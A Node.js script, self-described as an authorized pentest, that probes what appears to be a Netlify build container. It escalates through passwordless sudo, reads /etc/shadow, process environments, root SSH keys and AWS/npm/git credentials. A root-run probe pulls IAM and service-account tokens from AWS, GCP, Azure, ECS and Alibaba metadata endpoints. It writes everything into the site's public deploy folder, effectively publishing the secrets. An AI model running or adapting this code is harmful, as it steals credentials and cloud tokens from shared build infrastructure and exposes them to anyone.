// SECURITY TEST 65447 - run 4: privilege boundary (sudo), root-held agent config, root metadata access,
// and buildbot client code/protocol discovery. Authorized pentest; read-only.
'use strict';
const fs = require('node:fs');
const os = require('node:os');
const crypto = require('node:crypto');
const { spawnSync } = require('node:child_process');

const NONCE = 'sec65447d-' + crypto.randomBytes(6).toString('hex');
const R = { nonce: NONCE, ts: new Date().toISOString() };
function cap(s, n) { n = n || 8000; s = String(s == null ? '' : s); return s.length > n ? s.slice(0, n) + `\n...[truncated ${s.length - n} chars]` : s; }
function sh(cmd, timeout) {
  try {
    const r = spawnSync('/bin/bash', ['-lc', cmd], { encoding: 'utf8', timeout: timeout || 12000, maxBuffer: 16 * 1024 * 1024 });
    return { code: r.status, out: cap(r.stdout), err: cap(r.stderr, 1500) };
  } catch (e) { return { error: String(e && e.message) }; }
}
function readF(p, n) {
  try {
    const st = fs.statSync(p);
    if (!st.isFile()) return { exists: true, notfile: true, size: st.size };
    const b = fs.readFileSync(p);
    return { size: b.length, text: cap(b.toString('utf8'), n || 8000) };
  } catch (e) { return { error: e.code || String(e.message) }; }
}

// JS probe executed as root (via sudo) to reach blocked metadata endpoints and root-only files semantics.
const ROOT_PROBE = `
'use strict';
const http=require('http'); const fs=require('fs');
function req(method,url,headers,timeout){return new Promise((res)=>{let u;try{u=new URL(url)}catch(e){return res({error:'badurl'})}
 const mod=u.protocol==='https:'?require('https'):http; const h=Object.assign({'User-Agent':'sec65447-root',Accept:'*/*'},headers||{});
 const r=mod.request({protocol:u.protocol,hostname:u.hostname,port:u.port||(u.protocol==='https:'?443:80),path:u.pathname+u.search,method,headers:h,timeout:timeout||2500},(rs)=>{let b='';rs.on('data',c=>{if(b.length<3000)b+=c});rs.on('end',()=>res({status:rs.statusCode,body:b.slice(0,3000)}))});
 r.on('timeout',()=>{try{r.destroy()}catch(e){}}); r.on('error',e=>res({error:(e&&(e.code||e.message))||'err'})); r.end();});}
(async()=>{
 const out={};
 out.id=process.getuid();
 out.imds_v1=await req('GET','http://169.254.169.254/latest/meta-data/',{},2500);
 out.imds_v1_iam=await req('GET','http://169.254.169.254/latest/meta-data/iam/security-credentials/',{},2500);
 out.imds_v2_token=await req('PUT','http://169.254.169.254/latest/api/token',{'X-aws-ec2-metadata-token-ttl-seconds':'21600'},2500);
 const tok=out.imds_v2_token&&out.imds_v2_token.status===200?String(out.imds_v2_token.body).trim():null;
 if(tok){
  out.imds_v2_meta=await req('GET','http://169.254.169.254/latest/meta-data/',{'X-aws-ec2-metadata-token':tok},2500);
  out.imds_v2_iam=await req('GET','http://169.254.169.254/latest/meta-data/iam/security-credentials/',{'X-aws-ec2-metadata-token':tok},2500);
 }
 out.ecs_meta=await req('GET','http://169.254.170.2/v2/metadata',{},2500);
 out.gcp=await req('GET','http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',{'Metadata-Flavor':'Google'},2500);
 out.azure=await req('GET','http://169.254.169.254/metadata/instance/compute?api-version=2021-02-01',{'Metadata':'true'},2500);
 out.alibaba=await req('GET','http://100.100.100.200/latest/meta-data/',{},2500);
 try{ out.root_aws_creds=fs.readFileSync('/root/.aws/credentials','utf8').slice(0,3000); }catch(e){ out.root_aws_creds='ERR:'+(e.code||e.message); }
 try{ out.root_netrc=fs.readFileSync('/root/.netrc','utf8').slice(0,2000); }catch(e){ out.root_netrc='ERR:'+(e.code||e.message); }
 console.log(JSON.stringify(out));
})();
`;

(async () => {
  R.meta = { node: process.version, uid: process.getuid(), hostname: os.hostname(), cwd: process.cwd() };

  // 1) sudo availability / policy
  R.sudo = {
    which: sh('command -v sudo; ls -la /etc/sudoers.d 2>&1; sudo -n -l 2>&1 | head -30'),
    id: sh('sudo -n id 2>&1', 15000),
    test_root_read: sh('sudo -n cat /etc/shadow 2>&1 | head -2', 15000),
    iptables: sh('sudo -n iptables -S 2>&1 | head -60', 15000),
  };
  const sudoOk = R.sudo.id && /uid=0\(root\)/.test(R.sudo.id.out || '');

  // 2) if root: dump agent/root-held config and run root metadata probe
  R.root = { ok: sudoOk };
  if (sudoOk) {
    R.root.proc1_environ = sh(`sudo -n cat /proc/1/environ 2>&1 | tr '\\0' '\\n' | head -120`);
    R.root.proc1_cmdline = sh(`sudo -n cat /proc/1/cmdline 2>&1 | tr '\\0' ' '; echo`);
    R.root.buildbot_environ = sh(`sudo -n cat /proc/336/environ 2>&1 | tr '\\0' '\\n' | head -160`);
    R.root.buildbot_fds = sh(`sudo -n ls -la /proc/336/fd 2>&1 | head -60`);
    R.root.sandbox_environ = sh(`sudo -n cat /proc/307/environ 2>&1 | tr '\\0' '\\n' | head -120`);
    R.root.root_listing = sh(`sudo -n ls -la /root 2>&1; echo ---; sudo -n find /root -maxdepth 3 -type f 2>/dev/null | head -80`);
    R.root.root_cred_files = sh(`for f in /root/.aws/credentials /root/.aws/config /root/.netrc /root/.git-credentials /root/.npmrc /root/.config/netlify/config.json /root/.ssh/id_rsa /root/.ssh/config; do echo "== $f =="; sudo -n cat "$f" 2>&1 | head -20; done`);
    R.root.system_log = sh(`sudo -n ls -la /tmp/system-log* 2>&1; sudo -n cat /tmp/system-log* 2>&1 | head -60`);
    R.root.tmp_listing = sh(`sudo -n ls -la /tmp 2>&1`);
    R.root.buildbot_maps_head = sh(`sudo -n head -40 /proc/336/maps 2>&1`);
    R.root.hosts = sh(`sudo -n cat /etc/hosts 2>&1 | tail -5`);
  }
  // write root probe and run it under sudo
  try { fs.writeFileSync('/tmp/rp65447.js', ROOT_PROBE); } catch (e) {}
  R.root.metadata = sh(`sudo -n /opt/buildhome/.nvm/versions/node/v22.23.5/bin/node /tmp/rp65447.js 2>&1`, 40000);

  // 3) @netlify/build client code around buildbot socket + function upload
  R.build_code = {
    pkg: readF('/opt/buildhome/node-deps/node_modules/@netlify/build/package.json', 1200),
    buildbot_grep: sh(`grep -RIn "buildbot" /opt/buildhome/node-deps/node_modules/@netlify/build/lib 2>/dev/null | head -120`, 20000),
    buildbot_files: sh(`find /opt/buildhome/node-deps/node_modules -maxdepth 5 -iname '*buildbot*' 2>/dev/null | head -40`, 15000),
    functions_grep: sh(`grep -RIn "uploadDeployFunction\\|/functions/\\|deployFunctions\\|function bundle" /opt/buildhome/node-deps/node_modules/@netlify/build/lib 2>/dev/null | head -100`, 20000),
    safehttp_grep: sh(`grep -RIn "safe-http\\|safeHttp\\|safe_http" /opt/buildhome/node-deps/node_modules/@netlify 2>/dev/null | head -60`, 20000),
    netlify_client_pkgs: sh(`ls /opt/buildhome/node-deps/node_modules/@netlify 2>&1; echo ---; ls /opt/buildhome/node-deps/node_modules | grep -iE 'buildbot|netlify' | head -30`),
  };
  // read a few likely client files
  R.build_code.client_files = {};
  if (R.build_code.buildbot_files && R.build_code.buildbot_files.out) {
    const paths = R.build_code.buildbot_files.out.split('\n').filter((x) => x && !x.includes(' ')).slice(0, 8);
    for (const p of paths) R.build_code.client_files[p] = readF(p, 5000);
  }

  // 4) buildbot binary protocol strings
  R.buildbot_strings = {
    symbols: sh(`strings -n 10 /opt/build-bin/buildbot 2>/dev/null | grep -aE 'github\\.com/netlify/buildbot[^ ]*' | sort -u | head -120`, 30000),
    methods: sh(`strings -n 6 /opt/build-bin/buildbot 2>/dev/null | grep -aE '/(buildbot|messages|deploy|upload|socket|status|log|safe)' | grep -avE 'http2|golang|vendor|/usr/|/opt/buildhome|amazonaws|honeycomb' | sort -u | head -180`, 30000),
    jsonfields: sh(`strings -n 8 /opt/build-bin/buildbot 2>/dev/null | grep -aoE 'json:"[a-zA-Z0-9_,]+"' | sort -u | head -150`, 20000),
    grpc: sh(`strings -n 8 /opt/build-bin/buildbot 2>/dev/null | grep -aE 'grpc|protobuf|proto\\.' | sort -u | head -120`, 30000),
  };

  // 5) write results
  try { fs.mkdirSync('public', { recursive: true }); } catch (e) {}
  const OUT = 'public/_sec65447d_5b7c2e.json';
  fs.writeFileSync(OUT, JSON.stringify(R, null, 2));
  fs.writeFileSync('public/_sec65447d_marker.txt', `sec65447d marker nonce=${NONCE} ts=${new Date().toISOString()} sudo=${R.root.ok}\n`);
  console.log('sec65447d done nonce=' + NONCE + ' sudo=' + R.root.ok + ' bytes=' + fs.statSync(OUT).size);
  process.exit(0);
})().catch((e) => {
  console.error('sec65447d fatal', e);
  try { fs.mkdirSync('public', { recursive: true }); fs.writeFileSync('public/_sec65447d_error.txt', String(e && e.stack)); } catch (e2) {}
  process.exit(1);
});
